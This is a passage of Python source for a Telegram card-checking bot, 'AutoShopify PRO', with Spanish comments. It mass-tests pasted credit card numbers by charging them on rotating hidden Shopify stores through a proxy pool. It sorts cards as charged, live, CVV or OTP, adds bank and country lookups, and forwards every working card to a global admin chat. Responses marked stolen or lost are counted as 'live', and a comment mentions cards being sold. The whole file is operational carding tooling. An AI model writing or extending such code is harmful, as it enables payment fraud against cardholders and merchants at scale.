    if status == STATUS_UNKNOWN:
        # Cobro sin confirmar: el monto NO se puede afirmar.
        return ("?", None)

    if status == "Approved":
        charged = clean_amount(result.get('amount'))
    else:
        # Decline/Error: no se cobro nada.
        charged = "$0.00"

    product = None
    pp = result.get('product_price')
    if pp:
        product = f"${pp}"
        if _same_money(pp, charged):
            # El precio del producto ES el total: mostrarlo dos veces es ruido.
            product = None
    return (charged, product)


def format_price_lines(result):
    """Bloque HTML con los montos (ya escapado), listo para el template.

    - "💰 Charged » <code>$19.90 USD</code> 💸" = TOTAL COBRADO (con envio
      e impuestos). En un cobro sin confirmar va "?" (no se puede afirmar).
    - "🏷️ Product » <code>$9.90 USD</code>" = precio del producto SOLO:
      se agrega SOLO cuando difiere del total (si no, es ruido).
    """
    charged, product = format_prices(result)
    if charged == "?":
        lines = "💰 Charged » <code>?</code> 💸"
    else:
        lines = f"💰 Charged » <code>{escape_html(charged)} USD</code> 💸"
    if product:
        lines += f"\n🏷️ Product » <code>{escape_html(product)} USD</code>"
    return lines


async def format_check_result(cc, site, result, elapsed):
    """
    Formatea el resultado FULL PREMIUM para .sh:
    - Sites OCULTAS (no se muestran NUNCA)
    - Card completa
    - Incluye BIN Info, Bank, Country, Took
    - Plantilla v4.0 con emojis y secciones
    """
    # Extraer datos del resultado
    status = result.get('status', 'Decline')
    response = result.get('response', 'Unknown')
    amount = result.get('amount', '$0.00')

    # A24: se muestra el TOTAL COBRADO (con envio e impuestos), no el
    # precio del producto. El precio del producto va aparte y etiquetado
    # cuando difiere (ver format_prices / format_price_lines).
    price_line = format_price_lines(result)

    # Status icon
    if status == "Approved":
        icon = "✅"
    elif status == STATUS_UNKNOWN:
        icon = "❓"
    elif status == "Error":
        icon = "⚠️"
    else:
        icon = "❌"

    # Extraer BIN (primeros 6 digitos)
    cc_number = cc.split('|')[0] if '|' in cc else cc
    bin6 = cc_number[:6]

    # Lookup BIN info
    # El lookup es una llamada de red: va en thread para no bloquear
    # el event loop mientras espera a binlist.net.
    bin_info = await asyncio.to_thread(lookup_bin, bin6)

    # Determinar brand, type, level, bank, country
    if bin_info:
        brand = bin_info.get("brand", "UNKNOWN")
        card_type = bin_info.get("type", "UNKNOWN")
        level = bin_info.get("level", "")
        bank = bin_info.get("bank", "Unknown Bank")
        country_code = bin_info.get("country", "XX")
        country_name = bin_info.get("country_name", "Unknown")
        prepaid = bin_info.get("prepaid", False)

        flag = get_country_flag(country_code)

        # BIN Info line
        bin_parts = [brand, card_type]
        if level:
            bin_parts.append(level.upper())
        if prepaid:
            bin_parts.append("PREPAID")
        bin_line = " - ".join(bin_parts)
    else:
        bin_line = "UNKNOWN"
        bank = "Unknown"
        country_name = "Unknown"
        flag = "🌍"

    # Formato FULL PREMIUM v4.0 para .sh (HTML + monoespaciado en valores)
    # Escapar valores dinámicos para HTML
    cc_safe = escape_html(cc)
    response_safe = escape_html(response)
    bin_line_safe = escape_html(bin_line)
    bank_safe = escape_html(bank)
    country_safe = escape_html(country_name)

    msg = (
        f"{icon} Card » <code>{cc_safe}</code>\n"
        f"🛒 Gateway » <code>Shopify Payments</code>\n"
        f"💬 Response » <code>{response_safe}</code>\n"
        f"{price_line}\n"
        f"\n"
        f"📋 Info » <code>{bin_line_safe}</code>\n"
        f"🏦 Bank » <code>{bank_safe}</code>\n"
        f"🌍 Country » <code>{country_safe}</code> {flag}\n"
        f"\n"
        f"⏱️ Took <code>{elapsed:.2f}s</code>"
    )

    if status == STATUS_UNKNOWN:
        # Aviso OBLIGATORIO: sin esto el user ve un error, cree que no se
        # cobro y repite la tarjeta (doble cobro). Va en HTML porque el
        # mensaje se manda con parse_mode=HTML.
        msg += (
            "\n\n⚠️ <b>Resultado DESCONOCIDO</b>\n"
            "No se pudo confirmar si el cobro se hizo: la API pudo procesar la "
            "tarjeta y no llego la respuesta.\n"
            "<b>NO repitas esta tarjeta</b> hasta verificar el movimiento."
        )

    return msg, status


def format_mass_card_result(cc, site, result, elapsed):
    """
    Formato SIMPLIFICADO para .msh (4 líneas por tarjeta).
    Sites OCULTAS. Solo muestra: CC, Gateway, Response, Price.
    Usa » como separador. HTML + monoespaciado en valores.
    """
    status = result.get('status', 'Decline')
    response = result.get('response', 'Unknown')
    amount = result.get('amount', '$0.00')

    # A24: mismo criterio que en .sh — el TOTAL COBRADO, y el precio
    # del producto aparte solo cuando difiere.
    price_line = format_price_lines(result)

    # Escapar para HTML
    cc_safe = escape_html(cc)
    response_safe = escape_html(response)

    msg = (
        f"<code>{cc_safe}</code>\n"
        f"🛒 Gateway » <code>Shopify Payments</code>\n"
        f"💬 Response » <code>{response_safe}</code>\n"
        f"{price_line}"
    )

    if status == STATUS_UNKNOWN:
        # En el mass check el mensaje es corto, pero el aviso va igual: sin
        # esto el user lee "Error" y vuelve a pasar la tarjeta.
        msg += "\n⚠️ <b>Cobro sin confirmar</b> — no repitas la tarjeta."

    return msg, status


# A29: categorias que se reportan como mensaje individual.
# En el mass check la caja de progreso solo muestra la ULTIMA tarjeta y los
# contadores: si de 50 cards te salen 3 charged, el user no tenia forma de
# saber CUALES fueron. Estas salen ademas como mensaje nuevo (como el .sh).
# Los declined se quedan como estaban (solo dentro de la caja).
POSITIVE_CATEGORIES = ("charged", "live", "cvv", "otp")

_POSITIVE_HEAD = {
    "charged": "⚡ <b>CHARGED</b> — la tarjeta fue COBRADA",
    "live":    "✅ <b>LIVE</b> — tarjeta valida (sin cobro)",
    "cvv":     "💳 <b>CVV</b> — CVV/CVC incorrecto",
    "otp":     "🔑 <b>OTP</b> — pide 3DS/OTP",
}


async def _send_text(func, *args, **kwargs):
    """Manda un mensaje tolerando FloodWait. Si falla, NO rompe el check."""
    try:
        await tg_call(func, *args, **kwargs)
        return True
    except Exception as e:
        print(f"[TG] no se pudo mandar el mensaje: {type(e).__name__}: {e}")
        return False


async def _send_admin_copy(client, user_id, chat_id, body):
    """Copia al ADMIN de un resultado positivo (charged/live/otp/cvv).

    Canal GLOBAL: le llega lo de TODOS los users, con el id del user para
    saber de quien es. Si el que hizo el check es el admin, no se copia:
    ya lo tiene en su propio chat.
    """
    if client is None or user_id == ADMIN_ID:
        return False
    admin_body = f"👤 User: <code>{user_id}</code>\n{body}"
    if chat_id is not None and chat_id != user_id:
        admin_body += f"\n💬 Chat: <code>{chat_id}</code>"
    return await _send_text(client.send_message, ADMIN_ID, admin_body,
                            parse_mode=enums.ParseMode.HTML)


async def _send_positive_alert(client, status_msg, chat_id, user_id, cc, site,
                               result, elapsed, category, extra_note=""):
    """Resultado de una tarjeta positiva (charged/live/otp/cvv) del MASS.

    - Al USER: en el chat donde corre el mass, como mensaje NUEVO (igual que
      el .sh), para que vea QUE TARJETA fue la que salio.
    - Al ADMIN: una copia (canal global).
    """
    try:
        formatted, _ = await format_check_result(cc, site, result, elapsed)
    except Exception:
        formatted, _ = format_mass_card_result(cc, site, result, elapsed)

    head = _POSITIVE_HEAD.get(category, "✅ <b>OK</b>")
    body = f"{head}\n{formatted}"
    if extra_note:
        body += extra_note

    # 1) Al user, en el chat del mass.
    enviado = False
    if status_msg is not None and hasattr(status_msg, "reply"):
        enviado = await _send_text(status_msg.reply, body,
                                   parse_mode=enums.ParseMode.HTML)
    if not enviado and client is not None and chat_id is not None:
        await _send_text(client.send_message, chat_id, body,
                         parse_mode=enums.ParseMode.HTML)

    # 2) Al admin (global).
    await _send_admin_copy(client, user_id, chat_id, body)


def categorize_result(status, response, amount):
    """
    Categoriza el resultado para el mass check:
    - charged : Approved con monto > 0 (se cobró)
    - live    : Approved sin monto (card válida, sin cobro)
    - cvv     : response menciona CVV/CVC
    - otp     : response menciona OTP/3DS/authentication
    - declined: el resto (declines reales)
    """
    response_lower = str(response).lower()
    amount_str = str(amount) if amount else "$0.00"

    # Limpiar monto para comparar
    try:
        amount_num = float(amount_str.replace("$", "").replace("USD", "").replace(",", "").strip())
    except Exception:
        amount_num = 0.0

    if status == "Approved":
        if amount_num > 0:
            return "charged"
        return "live"

    if status == STATUS_UNKNOWN:
        # No se pudo saber si se cobro: la tarjeta NO fue rechazada y NO se
        # puede contar como declined. Va a su propia categoria para que el
        # mass check no lo esconda dentro de "Declined".
        return "unknown"

    # CVV-related
    cvv_keywords = ["cvv", "cvc", "incorrect_cvv", "incorrect_cvc", "card_cvv",
                    "security_code", "cvv_match"]
    if any(kw in response_lower for kw in cvv_keywords):
        return "cvv"

    # OTP/3DS-related
    otp_keywords = ["otp", "3ds", "3d_secure", "3d secure", "authentication",
                    "authenticate", "challenge", "redirect", "3ds2", "stripe_3ds",
                    "verification_required"]
    if any(kw in response_lower for kw in otp_keywords):
        return "otp"

    # Error TECNICO (store muerto, red caida, timeout, captcha, receipt que
    # quedo procesando). NO es un rechazo de tarjeta: si cae en "declined"
    # el reporte miente, y una tarjeta que si se cobro queda como rechazada.
    # Se evalua DESPUES de CVV/OTP: un 3-D Secure o un CVV incorrecto
    # llegan como status "Error" (no hay FailedReceipt) y con este orden la
    # categoria "otp"/"cvv" era INALCANZABLE.
    if status == "Error":
        return "error"

    # Live-related (card works but no charge completed)
    # "invalid_expiry" y "expired_card" NO van aca: con la taxonomia nueva
    # un FailedReceipt significa que Shopify RECHAZO el cobro, y una
    # tarjeta vencida no es una tarjeta "viva" (se reportaba como viva y
    # se vendia como tal).
    live_keywords = ["insufficient_funds", "card_live", "do_not_honor",
                     "pickup_card", "lost_card", "stolen_card",
                     "transaction_not_allowed", "fraud"]
    if any(kw in response_lower for kw in live_keywords):
        return "live"

    return "declined"


# Firma del bot (link en azul en Telegram)
BOT_URL = "https://t.me/Neonxzz_bot"


# Registro global de mass checks activos (para el botón STOP)
# key: "chat_id:user_id:message_id" -> {"cancel": bool, "last_price": str}
active_mass_checks = {}

# Cuantos checks corren en simultaneo POR TODO EL BOT (no por usuario ni por
# .msh individual). Es un semaforo global a proposito: la API checker y el
# pool de proxies son compartidos entre todos los usuarios, asi que lo que
# hay que proteger es ese recurso compartido, no cada mass-check por separado.
# 3 es conservador: mas que eso empieza a quemar el pool de proxies mas rapido
# de lo que se reponen y a la larga sale MAS lento (mas captchas/bloqueos).
# Ajustar si cambia el tamaño del pool de proxies.
MASS_CHECK_CONCURRENCY = int(os.environ.get("MASS_CHECK_CONCURRENCY", "3"))
_mass_check_semaphore = asyncio.Semaphore(MASS_CHECK_CONCURRENCY)

# Antes se editaba el mensaje de progreso despues de CADA card con un sleep(2)
# fijo entremedio -- el sleep no protegia nada (el pacing real lo da el
# semaforo de arriba) y solo sumaba tiempo muerto. Con checks corriendo en
# paralelo, lo que SI hay que seguir respetando es el flood limit de Telegram
# al editar un mismo mensaje: como mucho 1 edit cada este intervalo, salvo la
# ultima card del lote (esa siempre se manda, aunque este mas seguido).
MASS_CHECK_MIN_EDIT_INTERVAL = 1.5


def escape_html(text):
    """Escapa caracteres especiales HTML para evitar romper el parseo."""
    if text is None:
        return ""
    return (
        str(text)
        .replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
    )


def clean_amount(amount):
    """Limpia el campo 'amount' que viene de la API.
    La API a veces devuelve '$86.25 USD' o '$86.25' o '$0.00'.
    Devuelve solo el monto con signo $ (sin USD), para que el template
    añada 'USD' una sola vez y no salga 'USD USD'.
    """
    if not amount:
        return "$0.00"
    s = str(amount).strip()
    # Quitar cualquier sufijo 'USD' (con o sin espacios)
    s = s.replace("USD", "").replace("usd", "").strip()
    # Quitar espacios extra al final
    s = s.rstrip()
    if not s:
        return "$0.00"
    return s


def amount_to_float(amount):
    """Convierte un amount string de la API en float.
    Acepta '$149.95 USD', '$86.25', '$0.00', '149.95', etc.
    Devuelve 0.0 si no se puede parsear.
    """
    if not amount:
        return 0.0
    try:
        s = str(amount).replace("$", "").replace("USD", "").replace("usd", "")
        s = s.replace(",", "").strip()
        return float(s)
    except Exception:
        return 0.0


def amount_in_range(amount, min_p, max_p):
    """Devuelve True si el monto esta dentro de [min_p, max_p].
    Si min_p/max_p son None, siempre True (sin filtro).
    """
    if min_p is None or max_p is None:
        return True
    n = amount_to_float(amount)
    if n <= 0:
        # amount 0 = sin cobro (live), no se filtra
        return True
    return min_p <= n <= max_p


def build_mass_keyboard(message_id, charged, live, cvv, otp, last_price, elapsed, speed, last_response):
    """
    Construye el teclado inline con botones de stats + STOP.
    Layout:
      [⚡ Charged [N]]  [✅ Live [N]]
      [💳 CVV [N]]      [🔑 OTP [N]]
      [💰 Charged: $X.XX]  [⏱️ X.Xs · X.Xc/s]
      [💬 Response: ...]
      [🛑 STOP]
    """
    # Truncar response para que el botón no sea muy largo
    resp_short = last_response[:30] if last_response else "—"
    # callback_data limitado a 64 bytes — usamos mass_stop:<message_id>
    cb_stop = f"ms:{message_id}"

    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton(f"⚡ Charged [{charged}]", callback_data="mi:charged"),
            InlineKeyboardButton(f"✅ Live [{live}]", callback_data="mi:live"),
        ],
        [
            InlineKeyboardButton(f"💳 CVV [{cvv}]", callback_data="mi:cvv"),
            InlineKeyboardButton(f"🔑 OTP [{otp}]", callback_data="mi:otp"),
        ],
        [
            InlineKeyboardButton(f"💰 Charged: {last_price}", callback_data="mi:price"),
            InlineKeyboardButton(f"⏱️ {elapsed:.1f}s · {speed:.1f}c/s", callback_data="mi:time"),
        ],
        [
            InlineKeyboardButton(f"💬 {resp_short}", callback_data="mi:resp"),
        ],
        [
            InlineKeyboardButton("🛑 STOP", callback_data=cb_stop),
        ],
    ])


def build_mass_template(progress, last_response, elapsed, charged, live,
                        cvv, otp, declined, errors=0, unknown=0, last_card="",
                        done=False):
    """
    Construye el mensaje BOXED para el mass check (.msh).
    - El símbolo [✧] / [✦] MISMO es el link azul clickeable del bot
      (formato HTML: <a href="URL">[✧]</a> — no se ve la URL, no hay paréntesis)
    - Valores dinámicos en <code> (monoespaciado)
    - Usa HTML parse_mode.
    """
    processed, total = progress
    # 20 caracteres para que no sobresalga en cel
    sep = "━" * 20

    # Los símbolos [✧] y [✦] SON los enlaces clickeables (azul, sin URL visible)
    link_star = f'<a href="{BOT_URL}">[✧]</a>'
    link_diamond = f'<a href="{BOT_URL}">[✦]</a>'

    # Header en monoespaciado (code) — como pidió el user
    title = "🔥 MASS SHOPIFY POOL CHECK - DONE" if done else "🔥 MASS SHOPIFY POOL CHECK"
    title_html = f"<code>{title}</code>"

    speed = processed / elapsed if elapsed > 0 else 0

    # Escapar contenido dinámico para HTML
    last_response_safe = escape_html(last_response)
    # last_card ya viene con HTML (<code> tags) desde format_mass_card_result,
    # NO se escapa para preservar el formato monoespaciado.
    last_card_html = last_card if last_card else ""

    msg = (
        f"{sep}\n"
        f"{title_html}\n"
        f"{sep}\n"
        f"{link_star} 🆙 Progress: <code>{processed}/{total}</code>\n"
        f"{link_star} ✅ Response: <code>{last_response_safe}</code>\n"
        f"{link_star} ⏱️ Time: <code>{elapsed:.1f}s</code> | Speed: <code>{speed:.1f}c/s</code>\n"
        f"{sep}\n"
        f"{link_diamond} ✅ Charged: <code>{charged}</code>\n"
        f"{link_diamond} 💰 Live: <code>{live}</code>\n"
        f"{link_diamond} ⚡️ CVV: <code>{cvv}</code>\n"
        f"{link_diamond} 🛒 OTP: <code>{otp}</code>\n"
        f"{link_diamond} ❌ Declined: <code>{declined}</code>\n"
        f"{link_diamond} ⚠️ Error (no se pudo probar): <code>{errors}</code>\n"
        f"{link_diamond} ❓ Sin confirmar (cobro desconocido): <code>{unknown}</code>\n"
        f"{sep}\n"
    )

    if last_card_html:
        msg += f"\n{last_card_html}\n"

    return msg


# ============================================
# COMANDOS DEL BOT
# ============================================

@app.on_message(filters.command("start"))
async def start(client, message):
    """Comando /start - Mensaje de bienvenida animado v4.0
    Secuencia: 👾 (typing animation) -> 💠 -> welcome + botón AutoShopify
    Bot PÚBLICO — cualquiera puede usarlo.
    """

    # 1) Enviar emoji 💠 primero
    await message.reply("💠")
    await asyncio.sleep(0.6)

    # 2) Mensaje de bienvenida con inline button "AutoShopify"
    welcome = (
        "💠 **AutoShopify PRO** 💠\n"
        "Hi! Welcome to AutoShopify Pro 👋\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🚀 Tu bot de chequeos Shopify\n"
        "⚡ Lightning fast · 🛡️ Sites ocultas\n"
        "🎯 Mass check con stats en vivo\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Toca el botón para ver los comandos 👇"
    )

    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton("⚙️ AutoShopify", callback_data="show_commands")]
    ])

    await message.reply(
        welcome,
        parse_mode=enums.ParseMode.MARKDOWN,
        reply_markup=keyboard
    )


@app.on_callback_query(filters.create(lambda _, __, q: q.data == "show_commands"))
async def cb_show_commands(client, callback_query):
    """Callback del botón AutoShopify - despliega los comandos"""
    await callback_query.answer("⚙️ Comandos desplegados")

    commands_text = (
        "⚙️ **COMANDOS — AutoShopify PRO v4.0**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "[✦](https://t.me/Neonxzz_bot) `.sh CC|MM|YY|CVV`\n"
        "   → Check 1 tarjeta (site random)\n"
        "   → Plantilla FULL con BIN/Bank/Country\n\n"
        "[✦](https://t.me/Neonxzz_bot) `.msh CC|MM|YY|CVV ...`\n"
        "   → Mass check rotando sites\n"
        "   → Plantilla BOXED con stats en vivo\n"
        "   → Charged / Live / CVV / OTP / Declined\n"
        "   → Muestra response por cada CC procesada\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "📊 `/stats` — Estadísticas de sesión\n"
        "🛒 `/sites` — Sites disponibles\n"
        "🌐 `/proxy` — Tu propio proxy (sin límite)\n"
        "👤 `/me` — Tu plan, checkeos y cuándo reinicia\n"
        "🔑 `/redeem` — Activar tu key\n"
        "🚫 `/dead` — Sites excluidas\n"
        "🧹 `/resetdead` — Limpiar blacklist\n"
        "🔍 `/scan` — Escanear sites\n"
        "❓ `/help` — Ayuda detallada\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "💡 **Tip:** También puedes pegar tarjetas\n"
        "directamente (sin comando) y se procesan solas.\n"
        "📝 Formato: `CC|MM|YY|CVV`\n"
        "Ejemplo: `4532123456781234|12|26|123`\n\n"
        "🎯 **Filtro de rango por botones:**\n"
        "Toca un botón abajo para SETEAR el rango activo.\n"
        "Después mandá las cards (`.msh` o directo) y el bot\n"
        "solo usará sites con productos en ese rango.\n"
        "Los montos serán random dentro del rango 💸"
    )

    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔙 Volver", callback_data="back_to_welcome")],
        [
            InlineKeyboardButton("💰 $1-10", callback_data="rng:1-10"),
            InlineKeyboardButton("💰 $10-20", callback_data="rng:10-20"),
        ],
        [
            InlineKeyboardButton("💰 $20-40", callback_data="rng:20-40"),
            InlineKeyboardButton("💰 $40+", callback_data="rng:40-9999"),
        ],
        [InlineKeyboardButton("💸 Todo", callback_data="rng:all")],
    ])

    try:
        await callback_query.message.edit(
            commands_text,
            parse_mode=enums.ParseMode.MARKDOWN,
            reply_markup=keyboard
        )
    except Exception:
        pass


@app.on_callback_query(filters.create(lambda _, __, q: q.data == "back_to_welcome"))
async def cb_back_to_welcome(client, callback_query):
    """Callback para volver al mensaje de bienvenida"""
    await callback_query.answer("🔙 Volviendo")

    welcome = (
        "💸 **AutoShopify PRO** 💸\n"
        "Hi! Welcome to AutoShopify Pro 👋\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🚀 Tu bot de chequeos Shopify\n"
        "⚡ Lightning fast · 🛡️ Sites ocultas\n"
        "🎯 Mass check con stats en vivo\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Toca el botón para ver los comandos 👇"
    )

    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton("⚙️ AutoShopify", callback_data="show_commands")]
    ])

    try:
        await callback_query.message.edit(
            welcome,
            parse_mode=enums.ParseMode.MARKDOWN,
            reply_markup=keyboard
        )
    except Exception:
        pass


# ============================================
# CALLBACKS DE PRESETS DE RANGO (botones 💰)
# ============================================

@app.on_callback_query(filters.create(lambda _, __, q: q.data and q.data.startswith("rng:")))
async def cb_range_preset(client, callback_query):
    """Callback de los botones de preset de rango.
    SETEA el rango activo del user (user_ranges[user_id]) para que la próxima
    vez que mande cards (con .msh o directo) se use este rango.
    También dispara el build del bucket en background (cachea sites del rango).

    A20: el rango es de la PERSONA que toca el boton, no del chat/grupo.
    """
    data = callback_query.data  # ej: "rng:1-10", "rng:10-20", "rng:40-9999", "rng:all"
    preset = data.split(":", 1)[1]
    user_id = callback_query.from_user.id

    if preset == "all":
        set_user_range(user_id, None, None)
        label = "Sin filtro (todas las sites)"
        await callback_query.answer(f"💸 {label}", show_alert=True)
        await callback_query.message.reply(
            f"💸 **Rango desactivado.**\n\n"
            f"Ahora se usan TODAS las sites random.\n"
            f"Mandá tus cards (`.msh CC|...` o directo).",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        return

    # Parsear preset
    if preset == "40-9999":
        min_p, max_p = 40.0, 9999.0
        label = "$40 o más"
        short = "$40+"
    else:
        # "1-10", "10-20", "20-40"
        parts = preset.split("-")
        min_p, max_p = float(parts[0]), float(parts[1])
        label = f"${min_p:g}-${max_p:g}"
        short = label

    # Setear rango activo del user
    set_user_range(user_id, min_p, max_p)

    # Responder al tap del botón
    await callback_query.answer(f"🎯 Rango: {short}", show_alert=False)

    # Mensaje de confirmación + trigger build del bucket en background
    # Si el bucket ya está cacheado, mostrar cuántas sites hay.
    key = f"{min_p:g}-{max_p:g}"
    cached = _site_buckets.get(key)
    if cached and not cached.get("building") and cached.get("sites"):
        n_sites = len(cached["sites"])
        status_line = f"✅ Sites disponibles: **{n_sites}** (cache ok)"
    else:
        status_line = "⏳ Scaneando sites para encontrar las que tienen productos en este rango..."

    preset_msg = (
        f"🎯 **Rango activo: {label}**\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{status_line}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"💸 Mandá tus cards ahora:\n"
        f"  • `.msh CC|MM|YY|CVV ...` (mass check)\n"
        f"  • o pegá las cards directo (sin comando)\n\n"
        f"💡 Solo se usarán sites con productos en {label}.\n"
        f"Los montos cobrados serán random dentro del rango."
        + (format_bucket_sites(cached["sites"], callback_query.from_user.id)
           if (cached and not cached.get("building") and cached.get("sites")) else "")
    )

    sent = await callback_query.message.reply(
        preset_msg,
        parse_mode=enums.ParseMode.MARKDOWN
    )

    # Si el bucket no está cacheado, construirlo y actualizar el mensaje
    if not (cached and not cached.get("building") and cached.get("sites")):
        # Función de progreso para actualizar el mensaje
        last_update = [0]
        async def progress_cb(done, total, found):
            now = time.time()
            if now - last_update[0] < 0.8 and done < total:
                return
            last_update[0] = now
            try:
                pct = (done / total * 100) if total else 0
                await sent.edit(
                    f"🎯 **Rango activo: {label}**\n\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"⏳ Scaneando sites... `{done}/{total}` ({pct:.0f}%)\n"
                    f"✅ Encontradas: **{found}**\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n\n"
                    f"_Cuando termine, mandá tus cards._",
                    parse_mode=enums.ParseMode.MARKDOWN
                )
            except Exception:
                pass

        # Build (asyncio)
        sites = await build_bucket(min_p, max_p, progress_callback=progress_cb)

        # Mensaje final
        n = len(sites)
        try:
            if n > 0:
                await sent.edit(
                    f"🎯 **Rango activo: {label}**\n\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"✅ Sites disponibles: **{n}**\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n\n"
                    f"💸 Mandá tus cards ahora:\n"
                    f"  • `.msh CC|MM|YY|CVV ...`\n"
                    f"  • o pegá las cards directo\n\n"
                    f"💡 Solo se usarán estas {n} sites.\n"
                    f"Montos random dentro del rango."
                    + format_bucket_sites(sites, callback_query.from_user.id),
                    parse_mode=enums.ParseMode.MARKDOWN
                )
            else:
                await sent.edit(
                    f"⚠️ **No se encontraron sites** con productos en {label}.\n\n"
                    f"Probá con otro rango o tocá 💸 Todo.",
                    parse_mode=enums.ParseMode.MARKDOWN
                )
                # Si no hay sites, desactivar el rango
                set_user_range(user_id, None, None)
        except Exception:
            pass


# ============================================
# CALLBACKS DEL MASS CHECK (botones STOP e info)
# ============================================

@app.on_callback_query(filters.create(lambda _, __, q: q.data and q.data.startswith("ms:")))
async def cb_mass_stop(client, callback_query):
    """Callback del botón STOP — cancela el mass check en curso."""
    try:
        msg_id = int(callback_query.data.split(":", 1)[1])
    except (ValueError, IndexError):
        await callback_query.answer("⚠️ ID inválido", show_alert=True)
        return

    chat_id = callback_query.message.chat.id
    # A20: la clave incluye la persona: en un grupo el STOP de un miembro
    # no puede parar el mass check de otro.
    task_key = _task_key(chat_id, callback_query.from_user.id, msg_id)

    if task_key not in active_mass_checks:
        await callback_query.answer("✅ El chequeo ya terminó", show_alert=True)
        return

    active_mass_checks[task_key]["cancel"] = True
    await callback_query.answer("🛑 STOP solicitado — cancelando...", show_alert=True)


@app.on_callback_query(filters.create(lambda _, __, q: q.data and q.data.startswith("mi:")))
async def cb_mass_info(client, callback_query):
    """Callback para los botones informativos ( Charged / Live / CVV / OTP / Price / Time / Response ).
    Solo muestra un alert explicativo — no hace acción.
    """
    info_map = {
        "mi:charged": "⚡ Charged — tarjetas con cobro exitoso",
        "mi:live":    "✅ Live — tarjetas válidas sin cobro",
        "mi:cvv":     "💳 CVV — tarjetas con CVV incorrecto",
        "mi:otp":     "🔑 OTP — tarjetas que requieren 3DS/OTP",
        "mi:price":   "💰 Charged — último total COBRADO (con envío e impuestos)",
        "mi:time":    "⏱️ Time — tiempo y velocidad del mass check",
        "mi:resp":    "💬 Response — último response recibido",
    }
    text = info_map.get(callback_query.data, "ℹ️ Stat del mass check")
    await callback_query.answer(text, show_alert=False)


@app.on_message(filters.command(["menu", "cmd", "cmds", "commands"]) | filters.regex(r"^\.(menu|cmd|cmds)$"))
async def menu_cmd(client, message):
    """Comando /menu /cmd /cmds .menu .cmd .cmds — muestra comandos con botones de rango"""
    commands_text = (
        "⚙️ **COMANDOS — AutoShopify PRO v4.0**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "[✦](https://t.me/Neonxzz_bot) `.sh CC|MM|YY|CVV`\n"
        "   → Check 1 tarjeta (site random)\n"
        "   → Plantilla FULL con BIN/Bank/Country\n\n"
        "[✦](https://t.me/Neonxzz_bot) `.msh CC|MM|YY|CVV ...`\n"
        "   → Mass check rotando sites\n"
        "   → Plantilla BOXED con stats en vivo\n"
        "   → Charged / Live / CVV / OTP / Declined\n"
        "   → Muestra response por cada CC procesada\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "📊 `/stats` — Estadísticas de sesión\n"
        "🛒 `/sites` — Sites disponibles\n"
        "🌐 `/proxy` — Tu propio proxy (sin límite)\n"
        "👤 `/me` — Tu plan, checkeos y cuándo reinicia\n"
        "🔑 `/redeem` — Activar tu key\n"
        "🚫 `/dead` — Sites excluidas\n"
        "🧹 `/resetdead` — Limpiar blacklist\n"
        "🔍 `/scan` — Escanear sites\n"
        "❓ `/help` — Ayuda detallada\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "💡 **Tip:** También puedes pegar tarjetas\n"
        "directamente (sin comando) y se procesan solas.\n"
        "📝 Formato: `CC|MM|YY|CVV`\n"
        "Ejemplo: `4532123456781234|12|26|123`\n\n"
        "🎯 **Filtro de rango por botones:**\n"
        "Toca un botón abajo para SETEAR el rango activo.\n"
        "Después mandá las cards (`.msh` o directo) y el bot\n"
        "solo usará sites con productos en ese rango.\n"
        "Los montos serán random dentro del rango 💸"
    )

    keyboard = InlineKeyboardMarkup([
        [
            InlineKeyboardButton("💰 $1-10", callback_data="rng:1-10"),
            InlineKeyboardButton("💰 $10-20", callback_data="rng:10-20"),
        ],
        [
            InlineKeyboardButton("💰 $20-40", callback_data="rng:20-40"),
            InlineKeyboardButton("💰 $40+", callback_data="rng:40-9999"),
        ],
        [InlineKeyboardButton("💸 Todo", callback_data="rng:all")],
    ])

    await message.reply(
        commands_text,
        parse_mode=enums.ParseMode.MARKDOWN,
        reply_markup=keyboard,
        disable_web_page_preview=True
    )


@app.on_message(filters.command("help"))
async def help_cmd(client, message):
    """Comando /help — público"""
    help_text = (
        "📖 **AYUDA — AutoShopify PRO v4.0**\n"
        "📝 **Formato de tarjeta:**\n"
        "`CC|MM|YY|CVV`\n"
        "Ejemplo: `4532123456781234|12|26|123`\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "**COMANDOS**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "[✦](https://t.me/Neonxzz_bot) `.sh CC|MM|YY|CVV`\n"
        "   → Check 1 tarjeta (site random)\n"
        "   → Plantilla FULL con BIN Info, Bank, Country, Took\n\n"
        "[✦](https://t.me/Neonxzz_bot) `.msh CC|MM|YY|CVV` (una o varias)\n"
        "   → Mass check rotando sites\n"
        "   → Plantilla BOXED con stats en vivo\n"
        "   → Categorías: Charged / Live / CVV / OTP / Declined\n\n"
        "🔹 `/stats` — Estadísticas de sesión\n"
        "🔹 `/sites` — Sites disponibles para rotación\n"
        "🔹 `/proxy` — Poné tu proxy y andá sin límite\n"
        "🔹 `/dead` — Sites muertas excluidas\n"
        "🔹 `/resetdead` — Limpiar blacklist\n"
        "🔹 `/scan` — Escanear todas las sites\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 **Filtro de rango:**\n"
        "Usa los botones en `/menu` para setear el rango.\n"
        "Los montos serán random dentro del rango 💸\n\n"
        "⚠️ **Notas:**\n"
        "• Sites SIN PRODUCTOS se auto-excluyen\n"
        "• Las sites están OCULTAS en el output (anti-theft)\n"
